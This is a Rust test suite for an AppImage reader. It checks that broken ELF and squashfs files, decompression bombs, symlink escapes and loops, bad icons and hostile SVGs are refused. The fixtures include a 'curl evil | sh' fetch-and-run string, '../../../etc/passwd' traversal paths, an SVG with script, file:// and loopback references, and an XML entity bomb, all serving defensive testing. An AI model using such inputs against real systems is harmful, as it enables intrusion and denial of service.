//! T1 (broken files and decompression bombs are refused, without hanging or exhausting memory) and
//! the reading itself, for the three compressions AppImages use.

mod common;

use std::{fs::File, io::Read, io::repeat, time::Instant};

use backhand::compression::Compressor;
use common::*;
use koema_appimage::{
    answer::{IconNote, Reading, Reason},
    reader,
};

fn read_bytes(name: &str, bytes: &[u8]) -> Result<Reading, Reason> {
    let dir = scratch(&format!("leitura-{name}"));
    reader::read(File::open(write(&dir, "x.AppImage", bytes)).unwrap())
}

fn refused(name: &str, bytes: &[u8]) -> Reason {
    read_bytes(name, bytes).expect_err(name)
}

#[test]
fn reads_what_the_file_says_for_each_compression() {
    for (name, compressor) in [
        ("gzip", Compressor::Gzip),
        ("xz", Compressor::Xz),
        ("zstd", Compressor::Zstd),
    ] {
        let reading = read_bytes(
            name,
            &elf_with(
                b"\x41\x49\x02",
                &[],
                Some("gh-releases-zsync|a|b|latest|*.zsync"),
                &plain_squashfs(compressor),
            ),
        )
        .unwrap();
        assert_eq!(reading.name, "Harmless App", "{name}");
        assert_eq!(reading.version.as_deref(), Some("1.2.3"));
        assert_eq!(
            reading.categories,
            ["Utility", "Network"],
            "the unknown category is dropped"
        );
        assert_eq!(
            reading.update_info.as_deref(),
            Some("gh-releases-zsync|a|b|latest|*.zsync")
        );
        let icon = glib::base64_decode(reading.icon.as_deref().unwrap());
        assert!(icon.starts_with(b"\x89PNG"), "{name}");
        assert!(
            !icon.windows(4).any(|w| w == b"tEXt"),
            "the hostile text chunk is gone"
        );
        assert_eq!(reading.icon_note, None);
    }
}

#[test]
fn update_information_is_only_taken_when_it_looks_like_one() {
    for (info, expected) in [
        ("zsync|https://example.org/a.zsync", true),
        ("gl-releases-zsync|g|p|latest|*.zsync", true),
        ("curl evil | sh", false),
        ("zsync|a\nb", false),
    ] {
        let reading = read_bytes(
            "upd",
            &elf_with(
                b"\x41\x49\x02",
                &[],
                Some(info),
                &plain_squashfs(Compressor::Gzip),
            ),
        )
        .unwrap();
        assert_eq!(reading.update_info.is_some(), expected, "{info:?}");
    }
}

#[test]
fn what_is_not_a_type_2_appimage_with_a_squashfs_is_refused_by_name() {
    let squashfs = plain_squashfs(Compressor::Gzip);
    assert_eq!(
        refused("type1", &elf_with(b"\x41\x49\x01", &[], None, &squashfs)),
        Reason::Type1
    );
    assert_eq!(
        refused("noai", &elf_with(b"XYZ", &[], None, &squashfs)),
        Reason::NotAppImage
    );
    assert_eq!(refused("text", b"#!/bin/sh\necho hello\n"), Reason::NotAppImage);
    assert_eq!(refused("empty", b""), Reason::NotAppImage);
    assert_eq!(
        refused("nosquashfs", &elf_with(b"\x41\x49\x02", &[], None, &[7u8; 4096])),
        Reason::NoSquashfs
    );
    let mut dwarfs = b"DWARFS".to_vec();
    dwarfs.resize(4096, 0);
    assert_eq!(
        refused("dwarfs", &elf_with(b"\x41\x49\x02", &[], None, &dwarfs)),
        Reason::DwarFs
    );
    // the compressor id of a good image changed to LZO's, which backhand was not built with
    let mut lzo = plain_squashfs(Compressor::Gzip);
    lzo[20..22].copy_from_slice(&3u16.to_le_bytes());
    assert_eq!(
        refused("lzo", &elf_with(b"\x41\x49\x02", &[], None, &lzo)),
        Reason::UnknownCompression
    );
}

#[test]
fn broken_elf_numbers_are_refused() {
    let good = appimage(&plain_squashfs(Compressor::Gzip));
    let patched = |at: usize, bytes: &[u8]| {
        let mut b = good.clone();
        b[at..at + bytes.len()].copy_from_slice(bytes);
        b
    };
    assert_eq!(
        refused("shoff-huge", &patched(0x28, &u64::MAX.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("shoff-near-max", &patched(0x28, &(u64::MAX - 100).to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("shoff-at-end", &patched(0x28, &(good.len() as u64).to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("shnum-huge", &patched(0x3c, &u16::MAX.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("shnum-zero", &patched(0x3c, &0u16.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("shentsize", &patched(0x3a, &1u16.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(refused("big-endian", &patched(5, &[2])), Reason::Damaged);
    let used = u64::from_le_bytes(
        good[good.len() - plain_squashfs(Compressor::Gzip).len() + 40..][..8]
            .try_into()
            .unwrap(),
    ) as usize;
    for cut in [
        10,
        63,
        64,
        300,
        good.len() - plain_squashfs(Compressor::Gzip).len() + 50,
        good.len() - plain_squashfs(Compressor::Gzip).len() + used - 10,
    ] {
        assert!(read_bytes("cut", &good[..cut]).is_err(), "cut at {cut}");
    }
}

#[test]
fn broken_superblock_numbers_are_refused_before_backhand_builds_anything() {
    let squashfs = plain_squashfs(Compressor::Gzip);
    let patched = |at: usize, bytes: &[u8]| {
        let mut s = squashfs.clone();
        s[at..at + bytes.len()].copy_from_slice(bytes);
        appimage(&s)
    };
    assert_eq!(
        refused("inodes", &patched(4, &u32::MAX.to_le_bytes())),
        Reason::TooBig
    );
    assert_eq!(
        refused("fragments", &patched(16, &u32::MAX.to_le_bytes())),
        Reason::TooBig
    );
    assert_eq!(
        refused("used", &patched(40, &u64::MAX.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("inode-table", &patched(64, &u64::MAX.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("tables-span", &patched(72, &(1u64 << 40).to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("block-size", &patched(12, &3u32.to_le_bytes())),
        Reason::Damaged
    );
    assert_eq!(
        refused("version", &patched(28, &3u16.to_le_bytes())),
        Reason::NoSquashfs
    );
    // the same image with its metadata scrambled: whatever it is, it ends in a refusal
    let mut scrambled = squashfs.clone();
    for b in &mut scrambled[96..400] {
        *b = b.wrapping_mul(31).wrapping_add(7);
    }
    assert!(read_bytes("scrambled", &appimage(&scrambled)).is_err());
}

#[test]
fn a_loop_of_links_and_links_out_of_the_root_are_refused() {
    let build = |f: &dyn Fn(&mut backhand::FilesystemWriter)| {
        let mut w = writer(Compressor::Gzip);
        file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
        f(&mut w);
        appimage(&finish(w))
    };
    // the .desktop of the root is a loop of links
    let mut w = writer(Compressor::Gzip);
    link(&mut w, "/a.desktop", "b.desktop");
    link(&mut w, "/b.desktop", "a.desktop");
    assert_eq!(refused("loop", &appimage(&finish(w))), Reason::Damaged);
    let mut w = writer(Compressor::Gzip);
    link(&mut w, "/a.desktop", "../../../etc/passwd");
    assert_eq!(refused("climb", &appimage(&finish(w))), Reason::Damaged);
    // an icon that is a link out of the root, a loop, or a name that is a path: the app is read, the icon is not
    for (name, target) in [
        ("climb", "../../../etc/passwd"),
        ("loop", "loop-b"),
        ("dotdot-at-the-root", "../x"),
    ] {
        let reading = read_bytes(
            name,
            &build(&|w| {
                link(w, "/.DirIcon", target);
                link(w, "/loop-b", ".DirIcon");
            }),
        )
        .unwrap();
        assert_eq!(
            (reading.icon, reading.icon_note),
            (None, Some(IconNote::Damaged)),
            "{name}"
        );
    }
    // an absolute link means the image's own root, not the machine's
    let reading = read_bytes(
        "absolute",
        &build(&|w| {
            file(w, "/real/icon.png", &png(1, 1));
            link(w, "/.DirIcon", "/real/icon.png");
        }),
    )
    .unwrap();
    assert!(reading.icon.is_some());
    let reading = read_bytes("name-is-a-path", &build(&|w| link(w, "/.DirIcon", "/etc/passwd"))).unwrap();
    assert_eq!(reading.icon, None);
}

#[test]
fn an_icon_that_is_not_a_small_png_is_not_kept() {
    let build = |icon: &[u8]| {
        let mut w = writer(Compressor::Gzip);
        file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
        file(&mut w, "/harmless.png", icon);
        appimage(&finish(w))
    };
    let mut crc_broken = png(1, 1);
    let last = crc_broken.len() - 20;
    crc_broken[last] ^= 0xff;
    let mut critical = png(1, 1);
    critical.splice(8..8, [0, 0, 0, 0, b'Z', b'Q', b'X', b'Z', 0, 0, 0, 0]);
    for (name, bytes, note) in [
        ("jpeg", b"\xff\xd8\xff\xe0jfif".to_vec(), IconNote::Unsupported),
        ("giant", png(100_000, 100_000), IconNote::TooBig),
        ("zero", png(0, 5), IconNote::Damaged),
        ("crc", crc_broken, IconNote::Damaged),
        ("truncated", png(1, 1)[..40].to_vec(), IconNote::Damaged),
        ("critical-chunk", critical, IconNote::Damaged),
        (
            "over-the-byte-limit",
            {
                let mut p = png(1, 1);
                p.resize(3 << 20, 0);
                p
            },
            IconNote::TooBig,
        ),
    ] {
        let reading = read_bytes(name, &build(&bytes)).unwrap();
        assert_eq!((&reading.icon, reading.icon_note), (&None, Some(note)), "{name}");
        assert_eq!(reading.name, "Harmless App");
    }
}

#[test]
fn a_dotted_icon_name_cannot_point_out_of_the_image() {
    let mut w = writer(Compressor::Gzip);
    file(
        &mut w,
        "/harmless.desktop",
        DESKTOP
            .replace("Icon=harmless", "Icon=../../../etc/passwd")
            .as_bytes(),
    );
    let reading =
        reader::read(File::open(write(&scratch("iconpath"), "x", &appimage(&finish(w)))).unwrap()).unwrap();
    assert_eq!((reading.icon, reading.icon_note), (None, Some(IconNote::Missing)));
}

#[test]
fn bombs_are_refused_by_what_the_image_declares_and_by_what_it_yields() {
    let started = Instant::now();
    // 64 MiB of zeros is a few KiB in the image: an icon and a .desktop that big
    let mut w = writer(Compressor::Gzip);
    file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
    big_file(&mut w, "/harmless.png", repeat(0).take(64 << 20));
    let reading =
        reader::read(File::open(write(&scratch("bomb-icon"), "x", &appimage(&finish(w)))).unwrap()).unwrap();
    assert_eq!(reading.icon_note, Some(IconNote::TooBig));

    let mut w = writer(Compressor::Xz);
    big_file(&mut w, "/harmless.desktop", repeat(b'#').take(32 << 20));
    assert_eq!(refused("bomb-desktop", &appimage(&finish(w))), Reason::TooBig);

    // many small files: the tree is built, the limits hold, and it is fast
    let mut w = writer(Compressor::Zstd);
    file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
    for i in 0..3000 {
        file(&mut w, &format!("/usr/lib/f{i}"), b"x");
    }
    assert!(read_bytes("many-files", &appimage(&finish(w))).is_ok());

    // a tree deeper than the limit
    let mut w = writer(Compressor::Gzip);
    file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
    let deep = (0..70).map(|i| format!("d{i}")).collect::<Vec<_>>().join("/");
    w.push_dir_all(format!("/{deep}"), dir_header()).unwrap();
    assert_eq!(refused("deep", &appimage(&finish(w))), Reason::TooBig);
    assert!(started.elapsed().as_secs() < 60, "{:?}", started.elapsed());
}

#[test]
fn an_image_with_no_usable_desktop_is_refused() {
    let mut w = writer(Compressor::Gzip);
    file(&mut w, "/readme", b"hi");
    assert_eq!(refused("none", &appimage(&finish(w))), Reason::NoDesktop);
    for (name, text) in [
        ("no-name", "[Desktop Entry]\nType=Application\n"),
        ("link-type", "[Desktop Entry]\nName=x\nType=Link\n"),
        ("other-group", "[Other]\nName=x\n"),
    ] {
        let mut w = writer(Compressor::Gzip);
        file(&mut w, "/a.desktop", text.as_bytes());
        assert_eq!(refused(name, &appimage(&finish(w))), Reason::NoDesktop, "{name}");
    }
}

#[test]
fn a_hundred_megabyte_image_is_read_in_the_time_it_takes_to_open_it() {
    let mut w = writer(Compressor::Zstd);
    file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
    file(&mut w, "/harmless.png", &png(1, 1));
    big_file(
        &mut w,
        "/usr/bin/payload",
        Noise(0x9e3779b97f4a7c15).take(100 << 20),
    );
    let path = write(&scratch("hundred"), "big.AppImage", &appimage(&finish(w)));
    let size = std::fs::metadata(&path).unwrap().len();
    assert!(size > 100 << 20, "{size}");
    let started = Instant::now();
    let reading = reader::read(File::open(&path).unwrap()).unwrap();
    println!("100 MiB image ({size} bytes): read in {:?}", started.elapsed());
    assert_eq!(reading.name, "Harmless App");
}

fn svg_icon(name: &str, svg: &str) -> Reading {
    let mut w = writer(Compressor::Gzip);
    file(&mut w, "/harmless.desktop", DESKTOP.as_bytes());
    file(&mut w, "/harmless.svg", svg.as_bytes());
    read_bytes(name, &appimage(&finish(w))).unwrap()
}

#[test]
fn an_svg_icon_becomes_a_small_png() {
    let reading = svg_icon(
        "svg-plain",
        r##"<svg xmlns="http://www.w3.org/2000/svg" width="1000" height="500"><rect width="1000" height="500" fill="#c00"/></svg>"##,
    );
    let png = glib::base64_decode(reading.icon.as_deref().expect("drawn"));
    assert!(png.starts_with(b"\x89PNG") && reading.icon_note.is_none());
    let side = |at: usize| u32::from_be_bytes(png[at..at + 4].try_into().unwrap());
    assert_eq!((side(16), side(20)), (256, 128), "at most 256, in proportion");
}

#[test]
fn an_svg_that_points_at_files_and_addresses_shows_none_of_them() {
    let dir = scratch("svg-refs");
    let secret = write(&dir, "secret.png", &png(1, 1));
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let shape = r##"<rect width="64" height="64" fill="#080"/>"##;
    let plain = format!(
        r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="64" height="64">{shape}</svg>"#
    );
    let hostile = format!(
        r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="64" height="64">{shape}<script>alert(1)</script><image width="64" height="64" href="file://{0}"/><image width="64" height="64" xlink:href="{0}"/><image width="64" height="64" href="http://127.0.0.1:{port}/x.png"/><image width="64" height="64" href="../secret.png"/></svg>"#,
        secret.display()
    );
    let (a, b) = (svg_icon("svg-plain2", &plain), svg_icon("svg-hostile", &hostile));
    assert!(a.icon.is_some());
    assert_eq!(a.icon, b.icon, "the references drew nothing");
    assert!(listener.accept().is_err(), "nothing connected to the listener");
}

#[test]
fn an_entity_bomb_in_an_svg_ends_within_the_limits() {
    let started = Instant::now();
    let mut bomb =
        String::from("<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY a0 \"lolololololololololol\">");
    for i in 1..10 {
        bomb += &format!("<!ENTITY a{i} \"{}\">", format!("&a{};", i - 1).repeat(10));
    }
    bomb += "]><svg xmlns=\"http://www.w3.org/2000/svg\" width=\"10\" height=\"10\"><text>&a9;</text></svg>";
    let reading = svg_icon("svg-bomb", &bomb);
    assert!(reading.icon.is_none() || reading.icon_note.is_none());
    assert!(started.elapsed().as_secs() < 20, "{:?}", started.elapsed());
    assert_eq!(reading.name, "Harmless App");
}

#[test]
fn a_block_size_exponent_that_overflows_is_refused() {
    let mut s = plain_squashfs(Compressor::Gzip);
    for bits in [64u16, 65, 1000, u16::MAX] {
        s[22..24].copy_from_slice(&bits.to_le_bytes());
        assert_eq!(refused("blocklog", &appimage(&s)), Reason::Damaged, "{bits}");
    }
}

#[test]
fn the_squashfs_starts_after_the_last_section_when_that_ends_later_than_the_table() {
    let squashfs = plain_squashfs(Compressor::Zstd);
    let reading = read_bytes("late-section", &elf_data_after_table(&squashfs)).unwrap();
    assert_eq!(reading.name, "Harmless App");
    // a section that claims bytes beyond the file, or that overflows, is a damaged file
    let mut bad = elf_data_after_table(&squashfs);
    bad[64 + 64 + 32..64 + 64 + 40].copy_from_slice(&u64::MAX.to_le_bytes());
    assert_eq!(refused("late-overflow", &bad), Reason::Damaged);
    // SHT_NOBITS has no bytes in the file: its size does not move the squashfs
    let mut nobits = elf_data_after_table(&squashfs);
    nobits[64 + 64 + 4..64 + 64 + 8].copy_from_slice(&8u32.to_le_bytes());
    assert!(read_bytes("late-nobits", &nobits).is_err());
}
